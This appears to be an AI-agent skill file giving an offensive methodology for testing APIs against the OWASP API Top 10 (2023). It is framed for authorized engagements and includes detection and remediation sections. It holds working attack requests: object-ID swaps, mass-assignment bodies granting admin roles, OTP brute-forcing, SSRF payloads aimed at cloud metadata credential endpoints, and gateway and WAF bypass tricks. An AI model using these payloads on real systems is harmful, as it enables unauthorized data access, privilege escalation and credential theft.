---
name: godmode-api-security
description: "OWASP API Security Top 10 (2023) testing for authorized engagements: BOLA/object-level authz (API1), broken authentication (API2), BOPLA / mass assignment / excessive data exposure (API3), unrestricted resource consumption (API4), BFLA / function-level authz (API5), unrestricted access to sensitive business flows (API6), server-side request forgery (API7), security misconfiguration (API8), improper inventory / shadow-zombie endpoints (API9), and unsafe consumption of upstream APIs (API10). Covers REST, gRPC, GraphQL and JSON APIs, Swagger/OpenAPI spec discovery and parsing, auth-token handling, and tooling (Postman, kiterunner/kr, Burp, ffuf, mitmproxy, arjun). Load when testing any REST/gRPC/JSON API, parsing an OpenAPI/Swagger spec, or triaging a suspected authorization, auth, or data-exposure flaw in an API."
version: "1.2.0"
last_verified: "2026-12-25"
category: api
surface: "REST / gRPC API"
severity: critical
difficulty: intermediate
triggers:
  - "api security testing"
  - "owasp api top 10"
  - "bola"
  - "broken object level authorization"
  - "bfla"
  - "mass assignment"
  - "broken authentication api"
  - "swagger openapi testing"
  - "rest api pentest"
  - "grpc security"
tags:
  - api
  - authorization
  - owasp-api-top-10
  - rest
  - grpc
mitre:
  - T1190
  - T1078
cwe:
  - CWE-285
  - CWE-639
  - CWE-862
  - CWE-915
  - CWE-287
  - CWE-770
  - CWE-918
owasp:
  - "API1:2023"
  - "API2:2023"
  - "API3:2023"
  - "API4:2023"
  - "API5:2023"
  - "API6:2023"
  - "API7:2023"
  - "API8:2023"
  - "API9:2023"
  - "API10:2023"
  - "A01:2025"
  - "A07:2025"
capec:
  - CAPEC-1
  - CAPEC-180
tools:
  - postman
  - kiterunner
  - burp-suite
  - ffuf
  - mitmproxy
  - arjun
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-api-abuse
  - godmode-idor
  - godmode-jwt
  - godmode-graphql
  - godmode-ssrf
authorization: required
sources:
  - title: "OWASP API Security Project (Top 10 2023)"
    url: "https://owasp.org/www-project-api-security/"
    date: "2023"
    kind: standard
  - title: "OWASP API1:2023 — Broken Object Level Authorization"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/"
    date: "2023"
    kind: standard
  - title: "OWASP API3:2023 — Broken Object Property Level Authorization"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/"
    date: "2023"
    kind: standard
  - title: "OWASP WSTG — API Testing / BOLA"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/02-API_Broken_Object_Level_Authorization"
    kind: standard
  - title: "OWASP WSTG — Testing for Mass Assignment"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/20-Testing_for_Mass_Assignment"
    kind: standard
  - title: "PortSwigger Web Security Academy — API testing"
    url: "https://portswigger.net/web-security/api-testing"
    kind: docs
  - title: "Assetnote — Kiterunner: Contextual Content Discovery"
    url: "https://labs.assetnote.io/tool/release/2021/04/05/contextual-content-discovery.html"
    date: "2021-04"
    kind: research
  - title: "assetnote/kiterunner (kr) — tool"
    url: "https://github.com/assetnote/kiterunner"
    kind: tool
  - title: "Cobalt — Mass Assignment / APIs: Exploitation in the Wild"
    url: "https://www.cobalt.io/blog/mass-assignment-apis-exploitation-in-the-wild"
    kind: blog
  - title: "HackTricks — API / REST testing"
    url: "https://book.hacktricks.xyz/pentesting-web/rest-api-pentesting"
    kind: research
  - title: "Palo Alto Unit 42 — BOLA vulnerabilities in EasyAppointments (CVE-2023-3287/3288 privilege escalation via POST /admins)"
    url: "https://unit42.paloaltonetworks.com/bola-vulnerabilities-easyappointments/"
    date: "2023"
    kind: research
  - title: "OWASP Cheat Sheet — Mass Assignment"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html"
    kind: standard
  - title: "CVE-2025-2304 — Camaleon CMS mass assignment via permit! (password change)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-2304"
    date: "2025-03-14"
    kind: cve
  - title: "CVE-2024-0404 — AnythingLLM invite endpoint accepts role property"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-0404"
    date: "2024-04-16"
    kind: cve
  - title: "grpcurl README — TLS by default, -plaintext for cleartext"
    url: "https://github.com/fullstorydev/grpcurl"
    kind: tool
  - title: "Mazidi et al. — Mass assignment detection in REST APIs (arXiv:2405.01111)"
    url: "https://arxiv.org/abs/2405.01111"
    date: "2024-05"
    kind: research
  - title: "OWASP Cheat Sheet — GraphQL Security (batching, introspection, resource limits)"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html"
    kind: standard
---

# API Security — OWASP API Top 10 (2023) Offensive Methodology

APIs fail differently from classic web apps. There is rarely rendered HTML to attack; the bugs live in *authorization logic*, *object identifiers*, *object properties*, and *what the backend trusts about the caller*. Seven of the OWASP API Top 10 (2023) are authorization or auth problems, so the highest-yield work is systematic access-control testing with at least two accounts — not payload spraying. This skill is the top-level map; pivot to `godmode-idor`, `godmode-jwt`, `godmode-graphql`, `godmode-ssrf`, and `godmode-api-abuse` for depth.

> **Authorization:** Only test APIs within a written, authorized scope (signed engagement, bug-bounty policy, your own lab, or a CTF). Multi-account authorization testing can read or modify other tenants' data — use planted test accounts and canary objects, never real users' records. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Discover the surface** — find the spec (`/openapi.json`, `/swagger.json`, `/v3/api-docs`), the gateway, every version, and mobile/JS clients that call it.
2. **Enumerate endpoints** — import the spec into Burp/Postman; brute content with `kr` (kiterunner) using API-aware wordlists for what the spec hides (shadow/zombie routes).
3. **Establish identities** — register ≥2 users (A, B) in the same role and ≥1 in each privilege tier; capture each one's tokens. This is the prerequisite for BOLA/BFLA/BOPLA.
4. **Authorization matrix** — replay A's requests as B, as a lower role, and unauthenticated. Walk every object ID and every privileged function.
5. **Property & input layer** — mass assignment (API3), excessive data in responses, SSRF (API7) via URL-valued fields, injection into any sink.
6. **Rate / flow abuse** — resource consumption (API4) and sensitive business-flow abuse (API6).
7. **Trust boundaries** — misconfig (API8), inventory gaps (API9), and unsafe upstream consumption (API10).
8. **Prove impact safely**, then write up with remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

### Find the specification and the gateway

The spec is the single most valuable artifact: it hands you every route, method, parameter, and auth scheme.

```bash
# Common spec / docs locations — probe methodically
for p in openapi.json openapi.yaml swagger.json swagger.yaml \
         v2/api-docs v3/api-docs api-docs api/swagger.json \
         swagger-ui.html swagger/index.html docs redoc \
         graphql graphql/schema.json .well-known/openapi; do
  curl -sk -o /dev/null -w "%{http_code} %{url_effective}\n" "https://api.target.tld/$p"
done
```

- A `200` on a spec → import it directly (below). A `401/403` on `api-docs` but `200` on `swagger-ui.html` → the UI may fetch the spec with a token you can replay.
- Check JS bundles and mobile apps for base URLs, versioned paths, and embedded keys: `linkfinder`, `jsluice`, or grep decompiled APKs for `/api/`, `v1`, `v2`.

### Import the spec into your proxy / client

```bash
# Postman: Import > Link/File the OpenAPI spec → generates a collection of every call.
# Burp: Extensions > OpenAPI Parser / "APIKit" auto-discovers + builds a site map.
# Convert a spec to a request set for ffuf/nuclei:
cat openapi.json | jq -r '.paths | keys[]'          # every path
cat openapi.json | jq -r '.paths | to_entries[] | .key as $p | .value | keys[] | "\(.|ascii_upcase) \($p)"'  # method+path
```

### Brute what the spec hides — kiterunner (`kr`)

Generic dirbusting misses API routes (they need the right method, headers, and `Content-Type`). Kiterunner replays Assetnote's kitebuilder schemas so it probes routes the way a real client would.

```bash
# scan mode: replay API route schemas (methods/headers/paths a real endpoint expects)
kr scan https://api.target.tld -w routes-large.kite -x 10 -j 100 \
   -H "Authorization: Bearer $TOKEN"          # authenticated scan finds more
# brute mode: plain wordlist of paths
kr brute https://api.target.tld -w /path/to/api-wordlist.txt
# tune: --ignore-length to filter boilerplate 404/soft-404 bodies; -A for a built-in wordlist
kr scan https://api.target.tld -A apiroutes-240528 --ignore-length=1053
```

Shadow endpoints (undocumented), zombie endpoints (old versions still live), and internal `/admin`/`/debug` routes surface here → feeds API9 (improper inventory).

### Map parameters

```bash
# Discover hidden JSON/query params on an endpoint
arjun -u "https://api.target.tld/v1/users/me" -m JSON -H "Authorization: Bearer $TOKEN"
```

---

## Detection & Triage

Work the Top 10 as a checklist against two authenticated identities. The decision tree for each class is below.

### Establish the identity matrix first

| Identity | Purpose |
|---|---|
| **User A** | Owns objects (orders, files, profile) you note the IDs of |
| **User B** | Same role, different tenant/account — the "attacker" |
| **Low-priv** | Reduced role (member vs. admin) — for BFLA |
| **Unauth** | No token — for missing-auth and misconfig |

Capture a clean, working request for each sensitive action *as the legitimate owner*, then systematically swap the identity.

---

## Exploitation

### API1:2023 — Broken Object Level Authorization (BOLA)

The #1 API risk: the server acts on a client-supplied object identifier without verifying the caller owns it. Non-sequential IDs (UUIDs) only slow enumeration — they are **not** a fix; if you can obtain or leak another object's ID, access still succeeds.

```http
# Owner request (as User A), note the object id
GET /api/v1/orders/1007 HTTP/1.1
Authorization: Bearer <A_token>

# Attack: same request, B's token, A's object id
GET /api/v1/orders/1007 HTTP/1.1
Authorization: Bearer <B_token>
```

Decision tree:
- **200 with A's data** → BOLA confirmed. Impact = whatever the object exposes/controls.
- **403/404** → test other verbs (`PUT`/`PATCH`/`DELETE` may be unprotected even when `GET` is), nested IDs (`/orders/1007/items/55`), and ID in other positions (query, body, header `X-Account-Id`).
- **404 for everything** → try wrapping (`?id[]=1007`, `{"id":"1007"}` vs `{"id":1007}`), path vs. query, and GUID leakage from list endpoints.

ID sources when IDs look unguessable: list/search endpoints, `include`/`expand` params, export features, referral links, GraphQL node IDs, and error messages. See `godmode-idor` for enumeration tradecraft and `godmode-api-abuse` for chaining.

### API2:2023 — Broken Authentication

Attack the token lifecycle, not just the login form.

```http
# Credential stuffing / brute — but prefer logic flaws:
# - weak/absent lockout on /login, /otp/verify, /password/reset
# - JWT flaws: alg=none, weak HMAC secret, kid path traversal, jku/x5u injection  → godmode-jwt
# - API keys in URLs (logged), long-lived tokens, no rotation on password change
# - reset token predictable / leaked in response / not single-use
POST /api/v1/auth/otp/verify
{"user":"victim@test","otp":"000000"}      # no rate limit → brute the 6-digit space
```

Decision tree: if OTP/reset lacks rate limiting → `godmode-api-abuse` (batching/alias brute). JWT present → `godmode-jwt`. OAuth/SSO flows → check `redirect_uri`, `state`, PKCE, and token audience.

### API3:2023 — Broken Object Property Level Authorization (BOPLA)

Merges **mass assignment** (write properties you shouldn't) and **excessive data exposure** (read properties you shouldn't).

```http
# Mass assignment: add privileged fields the client UI never sends
PATCH /api/v1/users/me HTTP/1.1
Authorization: Bearer <B_token>
Content-Type: application/json

{"displayName":"b","role":"admin","isAdmin":true,"account_verified":true,"balance":999999}
```

- Discover property names from the GET response, the OpenAPI schema, and sibling endpoints (admin create-user often reveals `role`).
- Try nested/relational writes: `{"owner":{"id":1}}`, `{"user_id":1}`, `{"tenant":"other"}`.
- **Excessive data exposure**: compare the full object the API returns vs. what the UI shows — look for `passwordHash`, `ssn`, internal flags, other users' PII in list endpoints.

**BOPLA test method (write side):**

1. *Collect candidate properties*: every key in the GET/list response of the same object, the OpenAPI/GraphQL input types, admin or sibling "create" endpoints, JS bundles; then guess the rest with Param Miner ("Guess params") or Arjun (POST-JSON mode).
2. *Find the binder*: frameworks that copy all keys — Rails `permit!` (Camaleon CMS CVE-2025-2304 escalated via the password-change form), Spring `@ModelAttribute` without `@InitBinder setAllowedFields`, Laravel `$guarded` deny-lists, Mongoose `new Model(req.body)`, DRF `ModelSerializer` with `fields='__all__'` (Spring/Laravel/Mongoose mechanisms per the OWASP Mass Assignment Cheat Sheet).
3. *Send each candidate one at a time* on every write path: create, update (PUT full replace vs PATCH), invite-accept (AnythingLLM CVE-2024-0404 took `"role":"admin"` on `/api/invite/:code`), password change, import, and in JSON, form and query encodings; also nested (`{"user":{"role":"admin"}}`) and naming variants (`is_admin` / `isAdmin`).
4. *Re-read the object* (and from a second session) to confirm the property changed — unknown keys are often dropped silently.

**Read side**: ask for more than the UI does — `?fields=*`, `?expand=user,payment`, `?include=`, GraphQL fields the client never selects — and check list endpoints for neighbours' properties. A property readable by role A but not B is a BOPLA finding even when the object itself is allowed.

```http
# Excessive exposure: list endpoint leaking neighbors' fields
GET /api/v1/users?limit=50 HTTP/1.1      # returns emails/phones for all users?
```

### API4:2023 — Unrestricted Resource Consumption

```http
# Oversized page size / no upper bound
GET /api/v1/items?limit=1000000
# Expensive include graphs, recursive expand, large file/field uploads
GET /api/v1/report?expand=a.b.c.d.e
# Missing per-endpoint rate limit on costly operations (search, export, email send)
```

Measure, don't DoS: confirm the control is missing (e.g. 10k results returned, or 100 rapid requests all 200) and stop. See OPSEC below and `godmode-api-abuse`.

### API5:2023 — Broken Function Level Authorization (BFLA)

BOLA is "wrong object"; BFLA is "wrong *function*" — a low-priv user reaching an admin action.

```http
# As low-priv user, hit admin-only functions discovered in the spec / JS
GET  /api/v1/admin/users            Authorization: Bearer <lowpriv>
POST /api/v1/admin/users/55/ban     Authorization: Bearer <lowpriv>
PUT  /api/v1/users/55/role          {"role":"admin"}
```

- Swap HTTP method (`GET`→`POST`/`DELETE`), try `/v1/` vs `/internal/`, and guess admin verbs by symmetry with user verbs.
- Many gateways authorize by *path prefix*; path tricks (`/api/v1/admin/..;/`, case, `%2e`) can bypass — validate carefully.

### API6:2023 — Unrestricted Access to Sensitive Business Flows

Automatable abuse of a legitimate flow (bulk purchase/scalping, mass signups, comment/vote spam, promo-code draining). Deep-dived in `godmode-api-abuse`. Detect by asking: *what happens if I run this flow 10,000×/min with no human friction (no CAPTCHA, device check, or per-account cap)?*

### API7:2023 — Server-Side Request Forgery

Any field the server fetches is an SSRF sink: webhooks, `imageUrl`, `callbackUrl`, PDF/HTML render, SSO metadata URLs, `import from URL`.

```http
POST /api/v1/webhooks {"url":"http://169.254.169.254/latest/meta-data/"}   # cloud metadata
POST /api/v1/avatar   {"imageUrl":"http://127.0.0.1:8080/admin"}
```

Full methodology (filter bypass, metadata endpoints, blind SSRF via OAST) in `godmode-ssrf`.

### API8:2023 — Security Misconfiguration

```bash
# CORS: reflective/weak origin with credentials
curl -sk -H "Origin: https://evil.tld" -I https://api.target.tld/v1/me | grep -i access-control
# Verbose errors (stack traces → framework/version), debug endpoints, missing TLS/HSTS
# Default creds on admin/management ports; unauth actuator/metrics
curl -sk https://api.target.tld/actuator/env        # Spring Boot leak
```

### API9:2023 — Improper Inventory Management

Old versions and non-prod hosts often skip the security the current version added.

```bash
# Version rollback: current is v3 — do v1/v2 still answer, with weaker controls?
for v in v1 v2 v3 beta internal; do
  curl -sk -o /dev/null -w "$v: %{http_code}\n" "https://api.target.tld/$v/users/me" -H "Authorization: Bearer $TOKEN"
done
# Enumerate hosts: api-staging, api-dev, api2, legacy — subdomain/CT-log recon (godmode-asset-discovery)
```

### API10:2023 — Unsafe Consumption of APIs

The target trusts an upstream/third-party API blindly. If you can influence an upstream response (redirect to your server, poison a dependency, compromise a partner webhook), the target may process it without validation (injection, SSRF chains, data poisoning). Look for integrations where *you* control part of the data path.

### gRPC specifics

```bash
# TLS endpoint (443): grpcurl uses TLS by default — do NOT add -plaintext
grpcurl api.target.tld:443 list                          # reflection on -> enumerate services
grpcurl api.target.tld:443 describe package.Service      # methods + message types
grpcurl -d '{"id":1007}' api.target.tld:443 package.Service/GetOrder
grpcurl -insecure api.target.tld:443 list                # self-signed / internal CA (skips cert checks)
# Cleartext h2c only (e.g. internal :50051 or :80): -plaintext
grpcurl -plaintext grpc.internal.tld:50051 list
# Flags go BEFORE host and method. Metadata: -H 'authorization: Bearer <B>'
# No reflection? -import-path ./protos -proto svc.proto (or -protoset), or hit grpc-web / JSON transcoding
```

BOLA/BFLA/BOPLA all apply to gRPC methods — swap identities against `GetX`/`UpdateX`/`AdminX` RPCs exactly as with REST.

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump. Verify any CVE number and affected versions against the vendor advisory before reporting — do not cite from memory.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2023 | **OWASP API Top 10 2023 restructure** — new API3 BOPLA (merges mass assignment + excessive data exposure), API6 sensitive business flows, API4 renamed "Unrestricted Resource Consumption" | all API testing | Align reports to 2023 IDs — OWASP API Security Project |
| 2023-06 | **CVE-2023-3287 / CVE-2023-3288 (EasyAppointments)** — BOLA on `POST /admins` and `POST /providers` lets a low-priv user mint an admin/provider → direct privilege escalation (CVSS 9.9 / 7.7). Canonical "BOLA on a create endpoint = privesc" pattern | REST create endpoints with object-type in body | Palo Alto Unit 42 (verify version range before citing) |
| 2024-05 | **Mass-assignment prevalence study** — 25/100 sampled public REST APIs bound unintended request fields; 9 operations across 6 APIs confirmed exploitable. Confirms BOPLA is common, not theoretical | REST create/update endpoints | Mazidi et al. arXiv:2405.01111 |
| ongoing | **Mass assignment → privilege escalation** via `role`/`isAdmin`/relational/primary-key fields in signup, profile-update, and import endpoints; implicit upsert can overwrite *other tenants'* objects (cross-workspace takeover). Seen in LLM/app platforms (anything-llm, Flowise DocumentStore — verify CVE/GHSA ID + version before citing) | REST create/update endpoints | Cobalt "Mass Assignment in the Wild"; OWASP WSTG |
| ongoing | **Kiterunner contextual discovery** — route-schema replay finds shadow/zombie endpoints generic dirbusters miss | API9 inventory gaps | Assetnote Kiterunner |
| ongoing | **Version-rollback BOLA/BFLA** — `/v1` retains flaws patched in `/v3`; non-prod hosts skip new controls | API9 | OWASP API9:2023 |
| ongoing | **gRPC reflection enumeration** — `grpcurl list` exposes full method set; same authz bugs as REST | gRPC services | grpcurl docs |
| ongoing | **GraphQL as an API surface** — introspection dumps the schema; alias/batching bypasses per-request rate limits; node/global IDs leak object references for BOLA | GraphQL endpoints behind the API | OWASP GraphQL Cheat Sheet → pivot to `godmode-graphql` / `godmode-api-abuse` |

---

## Payload Arsenal

The curated requests above cover the common path. The **full test matrix** — a per-category checklist for all ten OWASP API:2023 risks (BOLA ID-position/verb sweep, mass-assignment field dictionaries per framework, excessive-exposure diffing, BFLA admin-verb guessing, API4 cost/pagination probes, API7 SSRF sink list, API8 misconfig probes incl. Spring actuator/CORS, API9 version-rollback matrix), plus spec-discovery one-liners, gRPC/GraphQL identity-swap recipes, and the gateway path-authz bypass set — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it when you need the exhaustive per-risk set for a specific endpoint.

High-signal inline picks (annotated for *why*):

```http
# BOLA — same object, swapped identity, every verb (200 w/ victim data = confirmed)
GET|PUT|PATCH|DELETE /api/v1/orders/{A_id}   Authorization: Bearer {B_token}
# ID in alternate positions a gateway may not guard
X-Account-Id: {A_id}        ?account_id={A_id}        {"id":"{A_id}"}   vs   {"id":["{A_id}"]}
# BOPLA mass-assignment field dictionary (add to any create/update body)
{"role":"admin","isAdmin":true,"is_staff":true,"verified":true,"approved":true,
 "balance":999999,"account_id":1,"owner":{"id":1},"tenant":"victim","id":1}
# BFLA — low-priv principal → admin function (guess by symmetry with user verbs)
POST /api/v1/admin/users/{id}/ban           PUT /api/v1/users/{id}/role {"role":"admin"}
# API7 SSRF sinks — any URL-valued field
{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
{"imageUrl":"http://metadata.google.internal/computeMetadata/v1/"}   # GCP (needs header)
# API8 misconfig quick wins
/actuator/env  /actuator/heapdump  /api-docs  /v3/api-docs  /.git/config  (+ reflected-Origin CORS)
```

## WAF / Filter / Defense Bypass

- **Gateway path authz bypass**: `..;/`, trailing `/`, `%2e%2e`, double-encoding, case, and matrix params (`;`) can route past prefix-based access rules — validate the backend actually served the protected resource.
- **Method override**: `X-HTTP-Method-Override: PUT`, `_method=DELETE` to reach verbs a WAF blocks.
- **Content-Type confusion**: send JSON as `application/x-www-form-urlencoded` or with a stray charset to dodge body inspection while the framework still parses it.
- See `godmode-waf-bypass` for the full technique set; validate each against the specific gateway/WAF behavior you observe.

---

## Proving Impact (Safe PoC)

- **BOLA/BFLA/BOPLA**: use two *planted* test accounts and a **canary object** you created in A. Show B reading/altering A's canary — never a real customer's record. Screenshot both requests (owner + attacker), the differing token, and the identical returned object ID.
- **Excessive exposure**: redact PII in the report; show field names and one masked sample, not a full dump.
- **Resource consumption**: demonstrate the *missing control* (one oversized response, a short burst) — do not sustain load or cause an outage.
- Capture timestamps and request IDs so the blue team can correlate.

---

## Detection / Defender View

- **In logs/telemetry**: one principal (token/user id) accessing many distinct object IDs in sequence (BOLA enumeration); a single account hitting admin/privileged routes it normally never calls (BFLA); `PATCH`/`POST` bodies containing unexpected privileged keys (`role`, `isAdmin`) — mass assignment; spikes in result-set size or endpoint latency (API4); requests to old API versions or non-prod hosts (API9).
- **Signatures/queries**: alert on authorization decisions where `object.owner_id != principal.id`; count distinct object IDs per principal per minute; diff request bodies against the endpoint's expected schema (reject unknown fields server-side and log them); WAF/gateway rules for metadata IPs (`169.254.169.254`) in URL-valued fields (API7).
- **Hunt**: list endpoints returning fields not shown in the UI; tokens used from new ASNs/geos; version-rollback traffic; 403→200 transitions after small request mutations.

## Remediation

- **Enforce object-level authz on every object access** — check `principal owns/may access object` server-side for every ID, every verb. Do not rely on unguessable IDs. (API1)
- **Property allowlists (DTOs)** — bind only explicitly permitted input fields; never auto-map request bodies onto ORM models. Serialize responses through an allowlist so no sensitive property leaks. (API3)
- **Centralized, deny-by-default function authz** — authorize by role/permission at the handler, not the gateway path prefix. (API5)
- **Strong auth** — lockout/rate-limit on login/OTP/reset, single-use short-lived reset tokens, rotate on credential change, validate JWT `alg`/signature/audience. (API2)
- **Per-endpoint rate & payload limits**, pagination caps, cost limits on expensive operations. (API4/API6)
- **Validate/allowlist outbound URLs**, block link-local/metadata ranges, no raw responses to the client. (API7)
- **Harden config**: least-privilege CORS, generic errors, disable debug/actuator in prod, TLS+HSTS. (API8)
- **Inventory & retire** old versions and non-prod exposure; document every endpoint. (API9)
- **Validate upstream data** as untrusted; pin/verify third-party endpoints. (API10)

## Engagement Cheatsheet

```bash
# 1. find + import the spec
curl -sk https://api.target.tld/openapi.json -o spec.json; jq -r '.paths|keys[]' spec.json
# 2. brute hidden/zombie routes
kr scan https://api.target.tld -w routes-large.kite -H "Authorization: Bearer $TOKEN"
# 3. identities A,B,lowpriv,unauth → capture a working request per sensitive action
# 4. BOLA: replay A's object requests with B's token (all verbs)
# 5. BOPLA: add role/isAdmin to update bodies; diff response fields vs UI
# 6. BFLA: low-priv hits /admin/* functions
# 7. API7: put http://169.254.169.254/ in any url-valued field  → godmode-ssrf
# 8. API9: version-rollback v1/v2 + staging/dev hosts
# prove with planted accounts + canary objects, screenshot owner vs attacker
```

## Pitfalls & OPSEC

- **False "BOLA"**: a 200 that returns *your own* data (server ignored the swapped ID) is not a finding — confirm the response is the victim object's data.
- **404 ≠ safe**: well-built APIs return 404 (not 403) for unauthorized objects to avoid confirming existence; probe verbs/positions before concluding.
- **Mass-assignment noise**: the field may be silently dropped — verify it actually changed state (re-GET the object).
- **Rate/consumption tests cause load**: cap bursts, never sustain; coordinate windows with the client; one oversized request proves the point.
- **Token hygiene**: don't cross-contaminate sessions in Burp — label tokens per identity; a stale cookie can fake a BOLA/BFLA.
- **Spec staleness**: the live API often exceeds the spec (shadow endpoints) and the spec often lists retired ones (zombies) — trust the wire, not the doc.

## Key References

- CWE-285 (improper authorization), CWE-639 (authorization bypass via user-controlled key / IDOR), CWE-862 (missing authorization), CWE-915 (mass assignment), CWE-287 (improper authentication), CWE-770 (resource allocation w/o limits), CWE-918 (SSRF); OWASP API1–API10:2023 (API1 BOLA, API2 Broken Authentication, API3 BOPLA, API4 Unrestricted Resource Consumption, API5 BFLA, API6 Sensitive Business Flows, API7 SSRF, API8 Security Misconfiguration, API9 Improper Inventory Management, API10 Unsafe Consumption of APIs); A01:2025, A07:2025; CAPEC-1, CAPEC-180; ATT&CK T1190, T1078.
- OWASP API Security Project (Top 10 2023) — https://owasp.org/www-project-api-security/
- OWASP API1:2023 BOLA — https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/ ; API3:2023 BOPLA — https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/
- OWASP Mass Assignment Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html ; CVE-2025-2304 (Camaleon CMS), CVE-2024-0404 (AnythingLLM)
- grpcurl — https://github.com/fullstorydev/grpcurl
- OWASP WSTG — API testing & mass assignment — https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy — API testing — https://portswigger.net/web-security/api-testing
- Assetnote Kiterunner — https://labs.assetnote.io/tool/release/2021/04/05/contextual-content-discovery.html and https://github.com/assetnote/kiterunner
- Cobalt — Mass Assignment in the Wild — https://www.cobalt.io/blog/mass-assignment-apis-exploitation-in-the-wild
- HackTricks — REST API pentesting — https://book.hacktricks.xyz/pentesting-web/rest-api-pentesting
